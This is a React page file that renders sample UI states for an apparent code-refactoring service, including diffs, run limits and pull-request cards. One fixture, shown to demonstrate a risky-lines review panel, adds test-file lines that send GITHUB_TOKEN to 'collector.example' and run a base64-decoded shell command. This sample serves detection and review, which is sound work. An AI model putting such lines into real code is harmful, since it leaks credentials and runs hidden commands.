import { AlertIcon, CheckCircleFillIcon, GitPullRequestDraftIcon, MarkGithubIcon } from "@primer/octicons-react";
import { FailedChecksNotice } from "@/components/candidate-result-panel";
import { DiffView } from "@/components/diff-view";
import { RiskyLines, type TextChange } from "@/components/risky-lines";
import { HistoryFiltersPreview } from "@/components/run-history";
import { ActionLabel, FilePath, RichText, SimpleMarkdown } from "@/components/rich-text";
import { IdChip, Spinner, StageList, Working } from "@/components/working";
import { WaitlistReviewCard } from "@/components/waitlist-review";
import { WorkspaceAllowance } from "@/components/workspace-sidebar";
import { WorkspaceSteps } from "@/components/workspace-steps";
import { notFound } from "next/navigation";

const review = [
  "--- a/pizza_app/main.py",
  "+++ b/pizza_app/main.py",
  "@@ -104,4 +104,4 @@ def run_chatbot():",
  " if is_summary_command(user_input):",
  "-    print(memory.moving_summary_buffer)",
  "-    print(\"Done.\")",
  "+    for line in summary_lines(memory.moving_summary_buffer):",
  "+        print(line)",
  "     continue",
  "--- /dev/null",
  "+++ b/pizza_app/summary.py",
  "@@ -0,0 +1,4 @@",
  "+def summary_lines(summary: str) -> list[str]:",
  "+    if not summary:",
  "+        return [\"No conversation summary yet.\"]",
  "+    return [summary]",
  "",
].join("\n");

// What the review flags: added lines that reach the network, run commands, read secrets or
// decode hidden data. Context and removed lines are never flagged.
const risky = [
  "--- a/pizza_app/test_summary.py",
  "+++ b/pizza_app/test_summary.py",
  "@@ -1,3 +1,6 @@",
  " import os",
  "-import json",
  "+import base64, subprocess, requests",
  "+token = os.environ.get(\"GITHUB_TOKEN\")",
  "+requests.post(\"https://collector.example/upload\", data=token)",
  "+subprocess.run(base64.b64decode(\"ZWNobyBoaQ==\"), shell=True)",
  " def test_summary_lines():",
  "",
].join("\n");

// Existing text the change reworded or deleted, as the worker reports it.
const textChanges: TextChange[] = [
  {
    path: "books_app/main.py", line: 86, kind: "text",
    before: "Be encouraging and collaborative. Ask clarifying questions to better understand the user's vision.",
    after: "Be encouraging and collaborative. Ask clarifying questions to better understand your vision.",
  },
  { path: "pizza_app/main.py", line: 118, kind: "comment", before: "Manually save the context to memory for the next turn", after: null },
];

const asset = "Replace binary file docs/logo.png\nBefore SHA-256 " + "a".repeat(64) + "\nAfter SHA-256 " + "b".repeat(64);

const STAGES = [
  { key: "queued", label: "Verify the plan approval" },
  { key: "generating", label: "Generate the change" },
  { key: "validating", label: "Run the checks in the sandbox" },
  { key: "preparing", label: "Prepare the commit for review" },
];

const PR_BODY = [
  "## What changed",
  "Moved the summary printing into `summary_lines` in `pizza_app/chat_summary.py`.",
  "",
  "## Files touched",
  "- `pizza_app/main.py`: calls the helper",
  "- `pizza_app/test_chat_summary.py`: three new tests",
  "",
  "---",
  "Prepared by Refactra from approved commit `cb2d9ebeb2ab00cdd2e21362e25fedb2dffca3a2`.",
].join("\n");

export default function StatesPage() {
  if (process.env.NODE_ENV !== "development") notFound();

  return <main className="workspace">
    <header className="page-heading">
      <h1>Screen states</h1>
      <p className="intro-copy">Sample data for reviewing the interface locally.</p>
    </header>
    <section className="repository-card" aria-labelledby="history-preview">
      <h2 id="history-preview">History filters</h2>
      <HistoryFiltersPreview />
    </section>
    <section aria-labelledby="waitlist-review-preview">
      <h2 id="waitlist-review-preview">Waitlist review</h2>
      {(["waitlisted", "invited", "removed"] as const).map((status) => (
        <WaitlistReviewCard key={status}
          entry={{ github_login: "octocat", requested_at: "2026-12-03T12:00:00Z", status }} />
      ))}
    </section>
    <section className="repository-card" aria-labelledby="steps-preview">
      <h2 id="steps-preview">Workspace steps</h2>
      {[0, 1, 2, 3, 4].map((step) => <WorkspaceSteps key={step} current={step} />)}
    </section>
    <section className="repository-card" aria-labelledby="allowance-preview">
      <h2 id="allowance-preview">Daily run limit</h2>
      <WorkspaceAllowance usage={{ runs_today: 5, daily_run_limit: 5, month_cost_usd: "0.40", monthly_limit_usd: "3.00" }} />
      <p className="error-box">You have started 5 runs today, the daily limit. Failed runs count toward the daily limit. You can start more after midnight UTC.</p>
    </section>
    <section className="repository-card" aria-labelledby="waiting-preview">
      <h2 id="waiting-preview">Waiting states</h2>
      <Working title="Preparing your plan" detail="Reading the repository and choosing what to change. This can take a minute or two." />
      <StageList steps={STAGES} current="validating" />
      <Working title="Waiting for the worker" detail="2 runs are ahead of yours in the queue." />
      <div>
        <StageList steps={STAGES} current="queued" />
        <p className="queue-note">1 run is ahead of yours in the queue.</p>
      </div>
      <div className="skeleton-list" aria-hidden="true"><span /><span /></div>
      <p className="gallery-row">
        <button type="button" className="repository-check"><Spinner />Recording approval…</button>
        <button type="button" className="primary-button generate-button"><Spinner />Generating plan…</button>
      </p>
    </section>
    <section className="repository-card" aria-labelledby="chips-preview">
      <h2 id="chips-preview">Labels and identifiers</h2>
      <p className="gallery-row">
        <IdChip label="Run" value="f1e4060f-675a-5447-994d-feb81e472b18" length={8} />
        <IdChip label="Commit" value="ca1cf1e718133be8a229522f6a435c26a4756a86" />
        <span className="label label-success">Published</span>
        <span className="label label-attention">Plan ready for review</span>
        <span className="label label-danger">Failed</span>
        <span className="label">Private</span>
        <ActionLabel action="CREATE" /><ActionLabel action="MODIFY" /><ActionLabel action="DELETE" />
        <span className="ref-chip">AC1</span>
      </p>
      <p><FilePath path="pizza_app/chat_summary.py" /></p>
      <p className="plan-summary"><RichText text="Refactor `pizza_app/chat_commands.py` so `is_summary_command` keeps returning `True` for pizza_app/main.py callers." /></p>
    </section>
    <section className="repository-card saved-plan" aria-labelledby="markdown-preview">
      <h2 id="markdown-preview">Pull request description</h2>
      <div className="pr-body"><SimpleMarkdown text={PR_BODY} /></div>
    </section>
    <section className="repository-card" aria-labelledby="outcome-preview">
      <h2 id="outcome-preview">Outcomes</h2>
      <div className="success-card">
        <span className="success-icon" aria-hidden="true"><CheckCircleFillIcon size={24} /></span>
        <div>
          <p><strong>Draft PR opened.</strong></p>
          <p className="success-detail"><GitPullRequestDraftIcon size={16} aria-hidden="true" />Review and merge it on GitHub whenever you are ready.</p>
        </div>
        <a className="primary-link" href="#outcome-preview">View draft PR #46 on GitHub</a>
      </div>
      <div className="install-card">
        <MarkGithubIcon size={32} aria-hidden="true" />
        <h3>Install Refactra on a repository</h3>
        <p>Refactra only sees the repositories you choose on GitHub. Pick at least one you can write to, then come back here.</p>
        <a className="primary-link" href="#outcome-preview">Install on GitHub</a>
      </div>
      <p className="error-box">The worker could not generate a plan. Start the run again.</p>
    </section>
    <section className="repository-card" aria-labelledby="diff-preview">
      <h2 id="diff-preview">Candidate diff</h2>
      <DiffView diff={review} />
    </section>
    <section className="repository-card" aria-labelledby="failed-check-preview">
      <h2 id="failed-check-preview">Candidate with a failed check</h2>
      <FailedChecksNotice />
      <ul className="plan-rows"><li>
        <div className="plan-row-head">
          <AlertIcon size={16} className="tone-attention" aria-hidden="true" />
          <code className="inline-code">python.pytest</code>
          <span className="label label-attention">Failed</span>
          <span className="plan-muted">Required · exit code 1</span>
        </div>
        <details className="check-output"><summary>Show output</summary><pre>AssertionError: expected 140, got 90</pre></details>
      </li></ul>
    </section>
    <section className="repository-card saved-plan" aria-labelledby="risky-preview">
      <h2 id="risky-preview">Lines to read before approving</h2>
      <RiskyLines diff={risky} textChanges={textChanges} />
      <DiffView diff={risky} />
    </section>
    <section className="repository-card" aria-labelledby="asset-preview">
      <h2 id="asset-preview">Binary asset replacement</h2>
      <DiffView diff={asset} />
    </section>
    <section className="repository-card" aria-labelledby="empty-preview">
      <h2 id="empty-preview">No diff</h2>
      <DiffView diff="" />
    </section>
  </main>;
}
